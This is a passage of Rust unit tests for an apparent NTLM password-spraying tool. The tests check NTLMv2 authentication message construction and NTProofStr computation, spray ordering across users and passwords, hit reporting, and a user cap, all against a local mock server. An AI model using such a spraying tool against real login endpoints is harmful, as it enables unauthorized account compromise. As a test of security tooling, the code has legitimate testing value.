        let (user_len, user_off) = field(t3, 36, 40);
        let (ws_len, ws_off) = field(t3, 44, 48);
        assert_eq!(lm_len, 24);
        assert!(lm_off >= 72);
        assert!(nt_off >= lm_off + lm_len);
        assert!(dom_off >= nt_off + nt_len);
        assert!(user_off >= dom_off + dom_len);
        assert!(ws_off >= user_off + user_len);
        assert!(ws_off + ws_len <= t3.len());
        assert_eq!(
            utf16le_to_string(&t3[user_off..user_off + user_len]),
            "alice"
        );
        assert_eq!(dom_len, utf16le(TEST_DOMAIN).len());
        let nt = &t3[nt_off..nt_off + nt_len];
        let (proof, blob) = nt.split_at(16);
        let v2 = hmac_md5(
            &nt_hash(TEST_PASSWORD),
            &utf16le(&format!("ALICE{}", TEST_DOMAIN)),
        );
        let expected = hmac_md5(&v2, &[SERVER_CHALLENGE.as_slice(), blob].concat());
        assert_eq!(proof, expected.as_slice(), "NTProofStr must verify against the fixed type-2 challenge");
    }

    #[tokio::test]
    async fn stop_on_first_hit_false_attempts_every_combination_in_spray_order() {
        let ctx = crate::tools::test_ctx();
        let (url, _captured, server) = spawn_ntlm_server().await;
        let out = NtlmSpray
            .execute(
                json!({
                    "url": url,
                    "users": ["alice", "bob"],
                    "passwords": ["WrongPass", TEST_PASSWORD],
                    "delay_ms": 0,
                    "stop_on_first_hit": false
                }),
                &ctx,
            )
            .await
            .unwrap();
        server.abort();

        assert_eq!(out.data["attempts"], 4, "all combinations must be attempted");
        let results = out.data["results"].as_array().unwrap();
        assert_eq!(out.data["hits"].as_array().unwrap().len(), 2);
        let order: Vec<(String, String, bool)> = results
            .iter()
            .map(|r| {
                (
                    r["user"].as_str().unwrap().to_string(),
                    r["password"].as_str().unwrap().to_string(),
                    r["hit"].as_bool().unwrap(),
                )
            })
            .collect();
        assert_eq!(
            order,
            vec![
                ("alice".into(), "WrongPass".into(), false),
                ("bob".into(), "WrongPass".into(), false),
                ("alice".into(), TEST_PASSWORD.into(), true),
                ("bob".into(), TEST_PASSWORD.into(), true),
            ],
            "spray order must be one password across all users before the next password"
        );
    }

    #[tokio::test]
    async fn user_cap_is_enforced() {
        let ctx = crate::tools::test_ctx();
        let users: Vec<String> = (0..51).map(|i| format!("u{i}")).collect();
        let err = NtlmSpray
            .execute(
                json!({"url": "http://127.0.0.1:9/ecp", "users": users, "passwords": ["p"], "delay_ms": 0}),
                &ctx,
            )
            .await
            .unwrap_err();
        assert!(err.to_string().contains("50"), "{err}");
    }

    #[test]
    fn blob_carries_type2_timestamp_and_eol_terminator() {
        let blob = build_client_blob(Some(SERVER_TIMESTAMP), &[], 0);
        assert_eq!(blob[0], 0x01);
        assert_eq!(blob[1], 0x01);
        assert_eq!(&blob[8..16], &SERVER_TIMESTAMP);
        assert_eq!(blob[24..28], [0, 0, 0, 0]);
        assert_eq!(&blob[28..32], &[0, 0, 0, 0]);
        let before = u64::from_le_bytes(filetime_now());
        let with_info = build_client_blob(None, &[1, 2, 3, 4, 5, 6], 1);
        let after = u64::from_le_bytes(filetime_now());
        let embedded = u64::from_le_bytes(with_info[8..16].try_into().unwrap());
        assert!(embedded >= before && embedded <= after);
        assert_eq!(with_info[with_info.len() - 4..], [0, 0, 0, 0]);
    }
}
